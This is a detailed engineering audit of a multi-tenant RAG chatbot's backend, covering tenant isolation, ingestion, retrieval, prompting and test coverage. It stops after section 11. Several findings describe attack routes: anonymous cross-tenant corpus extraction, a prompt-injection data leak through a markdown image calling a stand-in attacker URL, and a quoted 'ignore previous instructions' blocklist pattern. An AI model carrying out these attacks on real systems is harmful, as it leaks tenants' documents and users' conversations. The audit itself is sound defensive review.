# CampusBrain Engineering Audit (code-verified)

**Scope:** a read-only review of `backend/app`, `backend/alembic`, `backend/tests`, `tools/`, `frontend/src`, `docker/`, `.github/workflows/ci.yml`, the Dockerfiles and the `.env*.example` files. I treated every claim in the docs as a hypothesis and checked it against the code. I did not change any file. The only git commands I ran were read-only (`git ls-files`, `git log -p`, for the secret scan).

**Key to labels.** Classification: **IV** = implemented and verified by a meaningful test · **IT** = implemented but not tested enough · **PI** = partially implemented · **M** = missing · **BR** = broken or risky · **UN** = unnecessary at the current scale. Priority runs from P0 (most urgent) to P3. Unless marked "suspected", each finding is confirmed by reading the code.

---

## 0. Headline verdict

The core RAG path is real and carefully written: per-org Qdrant collections, org-scoped SQL everywhere, RRF hybrid search plus Jina rerank, citation renumbering, a no-evidence refusal, SSE streaming, and a Postgres `SKIP LOCKED` job queue.

There are four main weaknesses:
1. **Tenant isolation is weak by design on the public chat path.** No org's corpus can be made private.
2. **Data loss can be triggered from config.** An embedding-dimension mismatch silently deletes an org's whole Qdrant collection, and an anonymous chat request is enough to trigger it.
3. **Postgres and Qdrant are not reconciled.** Orphan vectors are served, and there is no delete or re-index API.
4. **Test coverage is thin where it matters.** Retrieval, fusion, the prompt and real ingestion have no tests. CI runs only the unit tier, and several integration tests are broken or write to whatever database `.env` points at.

---

## 1. Directory structure and module responsibilities

| Path | Responsibility |
|---|---|
| `backend/app/main.py` | App factory. Lifespan starts the in-process ingestion worker (`ingestion_queue.run_worker_loop`). Middlewares: error→500 with CORS headers, CORS, request-id/security headers/access log. Also `/health`, `/health/storage`, `/health/ready`, `/metrics`. |
| `app/core/` | `config.py` (pydantic-settings), `database.py` (engine/session), `dependencies.py` (`get_current_user`, `require_role`, `require_search_access`, `SearchPrincipal`), `security.py` (bcrypt, JWT), `rate_limit.py` (slowapi key func), `upload_policy.py` (ext↔MIME pairs, 100 MB), `observability.py` (JSON logs, ContextVars), `metrics.py` (in-memory counters). |
| `app/api/v1/` | Routers: `auth`, `documents`, `search`, `chat`, `audit`, `usage`, `evaluation`. |
| `app/services/` | `document_service.upload_document`, `ingestion_queue`, `document_processing_service.index_document`, `extraction/` (PyMuPDF, PaddleOCR, unstructured, cleaner), `chunking/recursive_chunker`, `retrieval_service`, `rag_service`, `prompt_templates`, `guardrails`, `audit_service`, `usage_service`, `eval_service`, `user_service`, `org_service` (unused). |
| `app/infrastructure/` | `vector_store` (Qdrant client, per-org collections), `storage` (boto3 S3/Supabase), `cache` (Upstash REST), `reranker` (Jina), `retry`, `llm/` (Gemini; OpenRouter is dead code), `embeddings/` (Gemini). |
| `app/repositories/` | `OrgScopedRepository` (`base.py:8-27`) plus thin Document/Collection/Chunk repos, and `vector_repository` (upsert/delete points). |
| `app/models/` | 9 ORM models (section 3). |
| `app/schemas/` | Pydantic I/O. `chunk.py`, `collection.py`, `organization.py` are unused. |
| `tools/ingest.py` | Operator CLI for bulk ingest, sha256 dedup, `--reindex`, `--forget` (the only deletion path). |
| `frontend/src` | React 18 SPA: public chat `/:orgSlug`, admin `/admin` upload, SSE client in `api/client.ts`. |

---

## 2. API endpoints (complete, from the routers)

| Method | Path | Auth | Role / notes | Rate limit |
|---|---|---|---|---|
| GET | `/health` | none | liveness, dependency-free | – |
| GET | `/health/storage` | **none** | returns `str(e)` from boto (`main.py:165-168`, `storage.py:91-99`) | – |
| GET | `/health/ready` | none | Postgres + Qdrant critical; storage non-fatal; reports error type names only | – |
| GET | `/metrics` | admin JWT **or service key** | `require_search_access` (`main.py:213-217`); counters are **global across tenants** | – |
| POST | `/api/v1/auth/login` | none | body `{org_id,email,password}` | 5/min |
| GET | `/api/v1/auth/me` | any valid JWT (any role) | | – |
| POST | `/api/v1/documents` | JWT | ADMIN, SUPER_ADMIN | 10/min |
| GET | `/api/v1/documents` | admin JWT or service key | paginated, org from credential | – |
| GET | `/api/v1/documents/{id}` | admin JWT or service key | org-scoped repo | – |
| GET | `/api/v1/documents/{id}/download` | JWT | ADMIN, SUPER_ADMIN; 15-min presigned URL; audited | – |
| GET | `/api/v1/documents/{id}/text` | admin JWT or service key | 250k-char cap | – |
| POST | `/api/v1/search` | admin JWT or service key | semantic/keyword/hybrid; audited | 60/min |
| POST | `/api/v1/chat` | **anonymous** | hard-wired to slug `"sitare"` (`chat.py:29,128-131`) | 120/min per key |
| POST | `/api/v1/chat/stream` | **anonymous** | SSE, slug `"sitare"` | 120/min |
| POST | `/api/v1/chat/stream/{org_slug}` | **anonymous** | SSE, any org by slug | 120/min |
| POST | `/api/v1/chat/{org_slug}` | **anonymous** | any org by slug | 120/min |
| GET | `/api/v1/audit-logs` | JWT | ADMIN, SUPER_ADMIN | – |
| GET | `/api/v1/usage/summary` | JWT | ADMIN, SUPER_ADMIN | – |
| GET | `/api/v1/evaluation/stats` | JWT | ADMIN, SUPER_ADMIN | – |
| GET | `/docs`, `/redoc`, `/openapi.json` | none | FastAPI defaults, never disabled (P3) | – |

**Endpoints that do not exist:** delete document, re-index document, retry a failed job, collection CRUD, org CRUD, user management, register. SUPER_ADMIN has exactly the same powers as ADMIN, and STUDENT/FACULTY can only call `/auth/me`.

---

## 3. Database schema and migrations

**Tables** (all include `org_id` FK → `organizations.id` with an index, except `organizations` itself):

- `organizations(id, name, slug UNIQUE, created_at, updated_at)`
- `users(id, org_id, email, hashed_password, role enum, created_at)` with `UNIQUE(org_id,email)`. There is no `is_active` or `disabled` column, so access can only be revoked by deleting the row.
- `collections(id, org_id, name, description)`
- `documents(id, org_id, collection_id FK, filename, mime_type, size_bytes, status enum, storage_key, content_hash(64, idx), page_count, extraction_method, created_at)`
- `chunks(id, document_id FK idx, org_id idx, page_number, chunk_index, text, search_vector TSVECTOR GENERATED ALWAYS ... STORED (GIN ix_chunks_search_vector), created_at)`
- `audit_logs(id, org_id, user_id NULLABLE (f3a1b2c4d5e6), action, resource_type, resource_id, detail TEXT, created_at idx)`
- `ingestion_jobs(id, org_id, document_id, user_id, status enum idx, attempts, max_attempts=5, last_error, claimed_at, next_attempt_at, created_at, updated_at)`, indexes `(status,next_attempt_at)` and `(status,claimed_at)`
- `usage_logs(id, org_id, user_id, document_id FK, request_id, operation, model, prompt/completion/total_tokens, latency_ms, created_at)`
- `eval_traces(id, org_id, request_id, question, retrieval_query, retrieved_chunk_ids TEXT csv, retrieved_scores csv, answer, cited_chunk_ids csv, refused, best_semantic_score, prompt_version, llm_model, embedding_model, retrieval_ms, llm_ms, created_at)`

**Migration chain** (17 revisions, linear, single head, verified via `down_revision`):
`d825fe6be5cf → 3fb7a1a13902 → 2f51c4079eb6 → 5c98794116b3 → fdc274667d36 → 05223f8d265e → 404d6ec7be9f → 7642de34db53 → 9a1c4e7b2d18 → b3e1f0a72c44 → c07a5d91e2b8 → a1b2c3d4e5f6 → b2c3d4e5f6a7 → c3d4e5f6a7b8 → d4e5f6a7b8c9 → e5f6a7b8c9d0 → f3a1b2c4d5e6 (head)`. CI runs `alembic upgrade head` on an empty Postgres 16.

Findings:
- **DB-1. No `ON DELETE` behaviour on any FK.** Evidence: grep for `ondelete|CASCADE` across `alembic/versions` and `app/models` returns nothing; `usage_logs.document_id` (`models/usage_log.py:27`) and `ingestion_jobs.document_id` (`models/ingestion_job.py:23`) both reference `documents`. Deleting a document row fails unless its jobs and usage rows are removed first (see ING-8). **BR, P1**
- **DB-2. The seed org's slug is `'default'`** (`b3e1f0a72c44` upgrade), while public chat hard-wires `DEFAULT_ORG_SLUG = "sitare"` (`api/v1/chat.py:29`), and `create_admin.py`, `tools/ingest.py` and `service_api_key_org_id` all default to org **1**. On a fresh database, `POST /chat` returns 404 until someone inserts or renames an org by hand. If an operator creates a *new* "sitare" org (id 2), admins upload into org 1 while the chatbot reads org 2. No migration or CLI creates orgs (`org_service.create_organization` is never called). **BR, P2**
- **DB-3. No uniqueness on `(org_id, content_hash)`** and API uploads never set `content_hash` (`document_service.py:55-63`). Uploading the same file twice gives two documents and duplicate vectors and citations. **PI, P2**
- **DB-4. No partial unique index on active jobs per document** (for example `UNIQUE(document_id) WHERE status IN ('pending','processing')`). This matters only once re-index or retry endpoints exist. **M, P3**
- **DB-5. `eval_traces` stores id/score lists as CSV TEXT.** Fine now, awkward for analysis later. **UN/P3**
- **DB-6. The hand-written revision ids** (`a1b2c3d4e5f6`, `b2c3d4e5f6a7`, ...) are valid but collision-prone if anyone copies the pattern. **P3**
- **DB-7. `alembic/env.py:15` passes `settings.database_url` to `config.set_main_option`.** A `%` in the DB password breaks ConfigParser interpolation. **P3**

---

## 4. Authentication and authorization

- **AUTH-1. JWT.** `core/security.py:18-26`: python-jose, HS256 (`config.py:27`), `exp` = 60 min (`config.py:28`), secret = `JWT_SECRET_KEY` env (required, **no length or entropy check**). Claims `sub, org_id, role, exp`; no `iss`/`aud`/`jti`/revocation. The server re-reads the user from the DB on every request (`dependencies.py:34`), so the role/org claims in the token are **not** trusted. That part is good. **IT** (`test_security.py::test_protected_route_returns_401_not_403`, `test_service_api_key.py`), **P2**
- **AUTH-2. `.env.example:12` ships a placeholder `JWT_SECRET_KEY` value (`dev_only_...`).** Nothing refuses to boot with it. A deployment made by copying `.env.example` would let anyone forge an admin token for any user id. **BR, P1**
- **AUTH-3. Password hashing:** bcrypt with `gensalt()` (12 rounds) in `security.py:10-15`. The only password policy (≥12 chars) is in `scripts/create_admin.py:75`. `authenticate_user` (`user_service.py:46-50`) skips bcrypt when the email is unknown, so response timing reveals which emails exist. **IT, P2**
- **AUTH-4. RBAC.** `require_role(*roles)` (`dependencies.py:45-51`) is used on upload, download, audit, usage and evaluation. `require_search_access` (`dependencies.py:65-101`) accepts a service key or an ADMIN/SUPER_ADMIN JWT. **IV** for anonymous/student rejection (`test_integration_api.py` RBAC tests, `test_security.py`), but those are integration-only and not in CI.
- **AUTH-5. Service API key.** A single global key `SERVICE_API_KEY`, compared in constant time (`dependencies.py:93`), mapped to `SERVICE_API_KEY_ORG_ID` (default 1). No rotation, no per-key org mapping, no scopes. **The code and README are inconsistent:** the comments at `dependencies.py:78-79` and `search.py:23-24`, and README ("accepted only on `POST /api/v1/search`"), are **false**. The key also unlocks `GET /documents`, `GET /documents/{id}`, `GET /documents/{id}/text` (full corpus text) and `GET /metrics`. Upload is correctly blocked. **IV** (`test_service_api_key.py`, 13 tests), doc mismatch **P2**
- **AUTH-6. Rate-limit key** (`rate_limit.py:16-45`): verified service key → own bucket, valid JWT → `user:<sub>`, otherwise `get_remote_address` = `request.client.host`. Storage is in-memory and per-process. **Suspected (medium confidence):** behind Render's proxy, uvicorn trusts `X-Forwarded-For` only from `FORWARDED_ALLOW_IPS` (default 127.0.0.1), and neither `render-start.sh:31` nor the Dockerfile sets that or `--proxy-headers`. If so, all anonymous traffic shares the proxy's IP: one global 120/min chat budget, and **5/min login for the whole internet**, so anyone can lock admins out. With `docker-compose.prod.yml` `--workers 4`, every limit is about 4× looser. **BR, P1**
- **AUTH-7. The token is stored in `localStorage`** (`frontend/src/api/client.ts:13-15`), so any XSS exfiltrates it. No XSS was found (SEC-6), so **P3**.

---

## 5. Multi-tenant isolation

**Postgres.** Every read and write I traced is scoped by `org_id` taken from the credential:
- `OrgScopedRepository.get` (`repositories/base.py:19-24`)
- `list_documents` (`documents.py:99`), `get_document_text` (`documents.py:184,188`, filters both document and chunk org)
- `download_document` (`documents.py:143`)
- `keyword_search` and `_discriminating_terms` SQL (`retrieval_service.py:112-114,144`)
- audit (`audit.py:27`), usage (`usage_service.py:85-110`), eval (`eval_service.py:90-98`)
- citation filename hydration (`chat.py:57`, `DocumentRepository(db, org_id)`)
- upload `collection_id` checked against the org (`document_service.py:42-45`)

No IDOR found. **IT:** `test_cross_tenant_document_access_is_impossible` exists but is broken (TEST-3).

**Qdrant.** One collection per org, `org_{id}` (`vector_store.py:19-23`). Semantic search only queries the caller's collection (`retrieval_service.py:46-47`). The payload carries `org_id` but is never filtered on, which is fine given separate collections. **IT** (no test).

**Cache.** Key `emb:{model}:{dim}:{sha256(query)}` (`cache.py:35-38`) has no tenant scope. It only stores the query embedding, which is tenant-independent, so nothing leaks. In theory, cache-hit timing reveals that *someone* asked a given question. **P3**

Findings:
- **ISO-1 (P0, BR, confirmed; intentional per the comment at `chat.py:32-41`). Any anonymous visitor can query any tenant's corpus.**
  - **Exploit:** an attacker who knows or guesses a slug calls `POST /api/v1/chat/{slug}` or `/chat/stream/{slug}`. They get LLM answers, plus a `retrieved` event listing filenames and pages, plus `citations[].excerpt` with the first 200 chars of chunks.
  - Slugs can be enumerated: unknown slugs return 404 `Unknown organization '<slug>'` (`chat.py:44-46`), known slugs return 200 or 422.
  - Prompts like "quote the context verbatim" extract chunk text.
  - **Why P0:** there is **no per-org "chat is public" flag** and no auth option on chat. The only control is a code comment saying "anything genuinely confidential must not be a chat corpus". Admins upload into the same corpus chat reads, so one confidential upload by any tenant becomes public. This contradicts the README's "multi-tenant platform" positioning.
- **ISO-2 (P2, BR). `/metrics` returns process-global counters** (`core/metrics.py`; `rag_service._log_answer` increments un-namespaced `rag.*` keys). Any org's admin, or the service key, sees every tenant's query volume, refusal rate and latency.
- **ISO-3 (P3). `DocumentRead` exposes `storage_key`** (`schemas/document.py:43`) to service-key callers. The key has an `org_id/uuid` shape and is low sensitivity.
- No place was found where `org_id` comes from user input on an authenticated path. Login takes `org_id` in the body (`schemas/auth.py:8`), but that only selects which account to authenticate.

---

## 6. Ingestion pipeline

**Flow:** `POST /documents` → `upload_document` (size check, libmagic sniff, ext/MIME pair check, S3 put, Document + AuditLog + IngestionJob in one commit; `document_service.py:19-83`) → `run_worker_loop` polls every 5 s (`ingestion_queue.py:181-204`) → `claim_next` (`UPDATE ... WHERE id = (SELECT ... FOR UPDATE SKIP LOCKED LIMIT 1) RETURNING id`, attempts incremented at claim; `ingestion_queue.py:62-87`) → `_process_one` in a thread (`:135-178`) → `index_document` (`document_processing_service.py:21-128`).

- **ING-1. File types.** pdf, txt, md, csv, xlsx, xls, docx, doc, pptx, ppt, json, html, xml (`upload_policy.py:17-31`). The image OCR branch (`extraction/router.py:31,51-52`) is unreachable because png/jpeg are not in the upload policy. **IV** for the rejection path only (`test_security.py::test_unsupported_file_type_is_rejected`, integration). Dead branch: **P3**
- **ING-2. Parsing.** PDF uses PyMuPDF `page.get_text()`. Pages with fewer than 20 chars get rasterized at the **default 72 dpi** (`ocr_extractor.py:36`, `get_pixmap()` with no matrix) and OCR'd with PaddleOCR. That resolution is poor for OCR. Office, text and HTML formats go through `unstructured.partition.auto`. **There is no table-structure extraction for PDFs** (plain text only). None of the extraction code is tested; it is stubbed in `conftest.py:57-64`. **IT, P2**
- **ING-3. Chunking.** `RecursiveCharacterTextSplitter(1000 chars, 200 overlap)`, applied per page, so chunks never span pages (`recursive_chunker.py:5-27`). The comment calls it "not tuned". No tests. **IT, P2**
- **ING-4. Embedding.** `gemini-embedding-001`, `output_dimensionality=768` (`embeddings/gemini_provider.py:35-45`). **One HTTP call per chunk, sequential, no batching** (`document_processing_service.py:82-96`; `batchEmbedContents` is not used). **No `taskType`** (RETRIEVAL_DOCUMENT vs RETRIEVAL_QUERY) is set, which costs retrieval quality. Retries: 3 attempts on 429/5xx/connect errors (`retry.py:36-62`). **PI, P2**
- **ING-5. Idempotency and re-index ("upsert-then-prune").** New chunk rows are flushed (ids become Qdrant point ids), vectors upserted, *then* stale points and rows deleted (`document_processing_service.py:60-126`). This fixes the old delete-first data-loss bug. **IV** (`test_document_processing_idempotency.py`, fake DB). **But:**
- **ING-6 (P1, BR, confirmed). Orphan vectors are created and then served.** Qdrant writes are not transactional. If anything fails *after* `upsert_chunks` (`:99`) — `delete_points` (`:123`), the flush, or the `db.commit()` that sets PROCESSED (`ingestion_queue.py:159-160`) — the rollback removes the new chunk rows but **their Qdrant points remain**, and Postgres sequences are not reused. The retry inserts a second set. `semantic_search` returns payload text straight from Qdrant (`retrieval_service.py:52-61`) **without checking that the chunk exists in Postgres**, so duplicate or stale chunks are served and cited indefinitely. `tools/ingest.py` has the same issue (`db.rollback()` after a failed `index_document`). Nothing reconciles the two stores.
- **ING-7. Queue semantics.**
  - Backoff is 30 s·2^(n-1) capped at 15 min with 25% jitter (`:42-49`); max_attempts = 5; terminal FAILED acts as the dead letter (no endpoint to inspect or retry).
  - Reaper: `recover_stale_jobs` resets `processing` jobs with `claimed_at` older than 15 min (`:109-132`).
  - **IT:** `test_ingestion_queue.py` checks status transitions with a stub. `test_integration_api.py` covers claim/reap against real Postgres, but it is **not in CI**, and its "cannot be claimed twice" test is sequential (TEST-4).
  - **Risk (P2, BR):** there is no heartbeat. A job running longer than 15 min (100 MB PDF, OCR, 1 embed call per chunk) gets reaped and re-claimed by **another** process under `--workers 4` (`docker-compose.prod.yml`) or multiple instances. Two concurrent `index_document` runs then race on the same document's "stale" set and can delete each other's chunks.
  - **P2:** the whole embedding loop runs inside one open DB transaction (flush at `:77`, commit later), which means long idle-in-transaction sessions on Neon.
- **ING-8 (P1, M/BR). Deletion.**
  - **No API delete.** The only path is `tools/ingest.py --forget` (`:199-249`). It deletes Qdrant points (`:234`), chunk rows, the S3 blob (`:236-244`), then `db.delete(document)` (`:245`), and commits once at the end.
  - Because of DB-1, the commit **fails with an FK violation** for any API-uploaded document (it has `ingestion_jobs` rows) and for any document with an `ingestion.embed` usage row.
  - **Failure scenario:** vectors and blob are already gone, the Postgres rollback restores the chunks, and the document stays keyword-searchable with no vectors and no file. I am confident in the FK failure for API-uploaded docs (jobs always exist). For tool-ingested docs it depends on Gemini returning `usageMetadata`.
- **ING-9 (P1, BR). Upload memory.** `content = await file.read()` (`documents.py:57`) reads the **entire body** before the 100 MB check (`document_service.py:28`). There is no streaming cap at the app layer. nginx caps at 50m only in the VPS path; Render has no proxy cap. On a 512 MiB instance an admin token (or a leaked one) can OOM the process, which also kills chat.
- **ING-10. Versioning.** None. No document version table, and a re-upload creates a new document.
- **ING-11 (P1, BR, confirmed). Postgres↔Qdrant consistency is undermined by `ensure_collection`** (`vector_store.py:33-56`). It **deletes and recreates the org's collection when the configured dimension differs**, and it runs on every `semantic_search` (`retrieval_service.py:43`), i.e. on every anonymous chat. See the P0 in section 7.

---

## 7. Retrieval

- **RET-1. Dense.** `semantic_search(org_id, query, top_k)` (`retrieval_service.py:39-61`): Qdrant `client.search` with cosine distance, deprecated in favour of `query_points`. No score threshold or filter. Query embeddings go through the optional Upstash cache (`_embed_query`, `:22-36`, TTL 6 h). **IT** (no test). P2
- **RET-2. Sparse.** `keyword_search` (`:128-162`): Postgres FTS (`to_tsvector('english')` GIN), OR-joined `to_tsquery`, `ts_rank` ordering. Before ranking, `_discriminating_terms` (`:92-125`) drops terms present in more than 10% of the org's chunks (`COMMON_TERM_RATIO`, `:77`). It runs **2 count subqueries per query term** (one is a full count of the org's chunks, repeated per term), which is O(terms × chunks). Parameterized, no SQL injection. This is not BM25 (no IDF in `ts_rank`; the doc-frequency filter is a heuristic). **IT** (no test). P2
- **RET-3. Fusion.** `hybrid_search` (`:165-209`): RRF with `RRF_K=60` (`:13`) and equal weights. Over-fetches `max(top_k*4, 20)` from each arm, keeps `semantic_score` for the refusal guardrail, then reranks the top `RERANK_CANDIDATES=20` (`:19`) with Jina `jina-reranker-v3` (`reranker.py:24-72`, 8 s timeout, fail-open to the fused order). **The reranker is IV** (`test_reranker.py`: realignment by index, every failure → None, out-of-range index ignored). **Fusion itself is untested.** P1 (testing)
- **RET-4. Missing pieces:**
  - **MMR / diversity: M.**
  - **Metadata filters: M.** `collection_id` exists on documents but retrieval cannot filter by it, and there is no collection API.
  - **Query rewriting: PI.** `_retrieve` (`rag_service.py:230-233`) just prepends all prior *user* turns. That is up to 12 × 4000 + 4000 chars (≈52 KB, `schemas/chat.py:9-27`), sent from an **anonymous** caller to embedding, FTS (hundreds of terms → hundreds of count subqueries) and the reranker. **P1, cost/DoS amplification.**
  - **Thresholds:** refusal if `best_semantic < 0.35` (`rag_service.py:22,242-243`). No rerank-score threshold.
- **RET-5 (P0, BR, confirmed). Config-triggered vector data loss.**
  - `vector_store.ensure_collection` (`vector_store.py:53-56`): `if existing_dim != dim: _client.delete_collection(name); _create(name, dim)`. It is called from `semantic_search` (`retrieval_service.py:43`) and `upsert_chunks` (`vector_repository.py:15`).
  - **Failure scenario:** an operator changes `EMBEDDING_DIM`, for example to 3072 "to use native dims", or a typo in the Render dashboard. The **first anonymous chat request** after deploy deletes every vector of that org.
  - Postgres chunks survive, but `best_semantic_score` becomes 0, so **every question is refused**. There is no API re-index; recovery needs `tools/ingest.py --reindex` from the original files (tool-ingested docs have no blob) or re-uploading.
  - Nothing confirms or logs the deletion. It is also 2 extra Qdrant round trips per query (P2 performance).
- **RET-6 (P1, BR, suspected but likely). A DB session is used after its dependency has closed it.**
  - With FastAPI **0.115.0**, `yield`-dependency teardown (`get_db` → `db.close()`) runs *before* a `StreamingResponse` body is iterated. That ordering was reverted only in 0.118.
  - `_stream_events` (`chat.py:94-114`) then uses the closed `Session` for `keyword_search` and filename hydration. SQLAlchemy silently checks out a **new connection that nothing closes** until GC.
  - Combined with `create_engine(...)` having **no `pool_pre_ping`** and default pool sizes (`database.py:6`), and Neon dropping idle connections, expect pool exhaustion or "SSL connection closed" errors under load.
  - This needs a runtime check; the code reading is solid.

---

## 8. Answer generation

- **GEN-1. Prompt.** `build_rag_prompt` (`prompt_templates.py:16-90`, `PROMPT_VERSION="v2"`) is a single user-role string with instructions, then history, then `Context:` with `[n] (document X, page Y)\n<text>` blocks, then the question. No system instruction, no delimiters or XML fencing around untrusted context, no `generationConfig` (temperature, max tokens). **IT** (no test of the prompt). P2
- **GEN-2. Citations.**
  - `keep_cited_sources` (`rag_service.py:31-83`) parses `[n]` and `[n, m]` (`CITATION_MARKER`, `:28`), drops out-of-range markers, renumbers contiguously, and returns `{index, document_id, page_number, chunk_id, excerpt=text[:200]}`. **IV** (`test_rag_citations.py`, 11 cases).
  - Validation is **range-only**. Nothing checks that the cited chunk supports the claim, and the excerpt is the first 200 chars of the chunk, not the supporting span. P2
- **GEN-3. No-evidence refusal.** The LLM is skipped when `not hits or best_semantic < 0.35` (`rag_service.py:242-262,307-323`). **IV** (`test_rag_streaming.py::test_refusal_short_circuits_without_ever_calling_the_llm`). A model-produced refusal is recorded as `refused=False`. P3
- **GEN-4. Streaming.**
  - `stream_answer` (`:286-378`) emits `retrieved`, then `delta`s, then a `done` event carrying renumbered text, citations and grounding. `GeneratorExit` is handled, so the partial answer is still logged. **IV** (`test_rag_streaming.py`, `test_chat_stream_sse.py`).
  - **Gap (P2):** any other exception mid-stream (a Gemini `RuntimeError("streamed no text")` at `gemini_provider.py:135-136`, httpx read errors) propagates after the 200 headers. There is no `error` SSE event, nothing reaches `eval_traces` or metrics for the failure, and the frontend only sees "connection ended without done" (`useChat.ts:174-178`).
- **GEN-5. Multi-turn.** History is client-supplied (`ChatTurn.role ∈ {user, assistant}`), so a client can fabricate "assistant" turns. It is bounded (12 turns × 4000 chars) and injected raw into the prompt (`prompt_templates.py:27-30`). It only affects the caller's own answer. P3
- **GEN-6. Prompt injection from retrieved content.** `sanitize_context` (`guardrails.py:6-20`) is a 5-regex blocklist ("ignore previous instructions", ...) that is trivially bypassed. There is no structural isolation. The frontend renders markdown **images** (react-markdown default), so an injected doc can make the model emit `![](https://attacker/?q=<history>)` and leak conversation data through the image request. That needs a poisoned upload, which is admin-only. **PI, P2**
- **GEN-7. Token usage.** Gemini `usageMetadata` → `TokenUsage` → `usage_service.record` (its own session, fail-open; `usage_service.py:36-71`) for `chat.generate` and `ingestion.embed`. Pricing table is empty, so cost is always $0 (`:28`). Query-time embedding and rerank tokens are **not** tracked. **IV** for recording (`test_rag_streaming.py` usage tests, `test_document_processing_idempotency.py` aggregation), **PI** for coverage. P3
- **GEN-8. PII.** The full question is logged (`rag_service.py:160`) and stored in `eval_traces.question`, with no retention or redaction policy. P2

---

## 9. LLM provider layer

- `GeminiProvider.generate` (`llm/gemini_provider.py:78-94`): raw httpx REST, `x-goog-api-key` header, timeout 120 s, `post_with_retry` with 3 attempts on 429/500/502/503/504/connect/timeout and 1/2/4 s backoff plus jitter (`retry.py`). Empty candidate → `RuntimeError` naming the `finishReason`. **IV** (`test_gemini_provider.py`, `test_retry.py`).
- `generate_stream` (`:96-143`): 2 attempts, connection-open only, SSE parse. **IV** (`test_gemini_streaming.py`).
- Model default is `gemini-3.5-flash-lite` (`config.py:74`). There is no startup check that the model exists.
- **No circuit breaker or concurrency cap.** Total latency per question can reach about 120 s × (1 + retries) while holding a threadpool slot and a DB connection. **PI, P2**
- **Caching:** query embeddings only, via Upstash REST (`cache.py`), fail-open with a 2 s timeout. **IV** (`test_cache.py`, `test_redis_usage_boundary.py`). LLM responses are not cached (correct).
- `OpenRouterProvider` and `LLM_MODEL`/`OPENROUTER_API_KEY` are dead code (`llm/provider.py:5-12`). **UN, P3**
- Each request builds a new `GeminiProvider()` / `GeminiEmbeddingProvider()` and a new httpx connection per call (module-level `httpx.post`, no shared client or keep-alive). P2 performance.

---

## 10. Evaluation infrastructure

- **Datasets: none.** There are no golden sets, question files or fixtures anywhere (globbed for eval/golden/dataset/questions). The code says so itself (`eval_service.py:7-12`).
- **What exists:** an `eval_traces` row per answer (`eval_service.record_trace`, fail-open) and `GET /evaluation/stats` → `trace_stats` (`eval_service.py:80-116`), which gives refusal_rate, uncited_answer_rate, avg_best_semantic_score and `scored_metrics_available: false`.
- **No offline harness, no recall/MRR/nDCG, no faithfulness or LLM-judge scoring, no regression gate in CI.** **M, P1** for a RAG product. Docs that mention RAGAS (`Roadmap.md`, `prd.md`) describe aspirations, not code.

---

## 11. Tests

There are 23 test files. **CI runs 15 of them** (`ci.yml`, fast tier). The fast tier needs **no live services**, but `Settings` requires the env vars listed in section 18. Integration-tier files import `app.main`, which makes a boto3 `head_bucket` call at import time (`storage.py:55`). They need real Postgres (migrated, org 1 present), Qdrant and S3.

| File | What it actually verifies | Infra | In CI | Notes |
|---|---|---|---|---|
| `test_audit_service.py` | `audit_service.record` builds an `AuditLog` with the right fields (stub session) | none | yes | shallow |
| `test_audit_expansion.py` | login → `user.login` row; failed login not audited; admin and service-key searches audited (`user_id` NULL for key) | PG, S3 import | no | creates admin users with password `pass1234` in org 1, never cleaned up |
| `test_cache.py` | disabled without URL; get after set; transport error → miss; namespaces isolated | none | yes | good |
| `test_chat_org_routing.py` | `_org_id` slug → id; unknown slug → 404 (no fallback) | none (stub DB) | yes | good |
| `test_chat_stream_sse.py` | SSE framing, citation and filename hydration, `/stream` route precedence | none | yes | good |
| `test_document_processing_idempotency.py` | upsert before delete; crash during embedding leaves old chunks; usage aggregated | none (fake DB) | yes | does not cover the post-upsert failure orphan case (ING-6) |
| `test_document_read_api.py` | list/get/text auth, pagination, filters, page ranges, ordering | PG **with live data** | no | runs "against the live corpus"; skipped unless `DATABASE_URL` is set (in docker-compose dev only `POSTGRES_*` is set, so it silently skips); mutates global `settings.service_api_key` without restoring it |
| `test_eval_service.py` | `record_trace` fail-open; refusal recorded; retrieval_query recorded | none | yes | `test_stats_does_not_claim_scored_metrics...` is **tautological** (empty stub → early return; forbidden keys can never appear) |
| `test_gemini_provider.py` | text join, usage extraction, empty-candidate error | none | yes | good |
| `test_gemini_streaming.py` | SSE line parsing, sentinel usage chunk, empty stream raises, retry on 5xx, no retry on 4xx | none | yes | good |
| `test_ingestion_queue.py` | backoff growth and cap; `mark_completed` / `mark_failed_or_retry` transitions | none (stub) | yes | `claim_next` SQL, `_process_one` and the worker loop are untested here |
| `test_integration_api.py` | claim/reap against real PG; RBAC 401/403/200 on usage/eval/audit; signed download URL; cross-tenant 404 | PG, S3 | no | **broken:** the cross-tenant test inserts `Document(org_id=999)`, which violates the FK unless org 999 exists. The "claimed twice" test is sequential, not concurrent, and **drains every pending job in the target DB**. `allow_an_admin[/audit-logs]` will 500 after `test_audit_expansion` has run (SEC-1). |
| `test_observability.py` | request id in logs; JSON formatter; log injection; metrics math; `/metrics` 401; liveness vs readiness | S3 import; one test needs PG + Qdrant | no | good |
| `test_rag_citations.py` | `keep_cited_sources` (11 cases) | none | yes | good |
| `test_rag_streaming.py` | refusal short-circuit, deltas then done, usage recording, disconnect logging, retrieved event | none (`hybrid_search` stubbed) | yes | good, but retrieval is mocked out |
| `test_redis_usage_boundary.py` | grep guard: Redis mentioned only in allowed files; cache fail-open | none | yes | architectural lint, not behaviour |
| `test_reranker.py` | score realignment, no key → None, failures → None | none | **no** (excluded for no stated reason, pure unit) | good |
| `test_retry.py` | retry classification and backoff | none | yes | good |
| `test_security.py` | no `/register`; storage key traversal-safe; 401 vs 403; chat public; non-admin cannot upload; anonymous rejected; ELF rejected | PG, S3 | no | **uploads a real file and enqueues a real job in org 1** of whatever DB `.env` points to |
| `test_security_headers.py` | nosniff, DENY, no-referrer on 200 and errors; anonymous logs no tenant | S3 import | no | good |
| `test_service_api_key.py` | key → org, wrong key 401, no DB touch, feature-off, JWT paths, rate buckets | none | yes | good |
| `test_usage_service.py` | cost table default 0; rate math; record fail-open | none | yes | first test is near-trivial |

**Untested entirely:** `hybrid_search`/RRF, `keyword_search`, `_discriminating_terms`, `semantic_search`, `ensure_collection`, `build_rag_prompt`, `sanitize_context` (stubbed out in streaming tests), `upload_document` (integration only), extraction and chunking, `_process_one` and the worker loop, rate limiting behaviour, CORS, `/documents/{id}/download` (integration only), the frontend (no test framework; `verify-markdown.mjs` exists but is not run in CI).

- **TEST-1 (P1).** Retrieval and generation quality has zero automated coverage, and CI never runs a single test against Postgres even though CI starts a Postgres service.
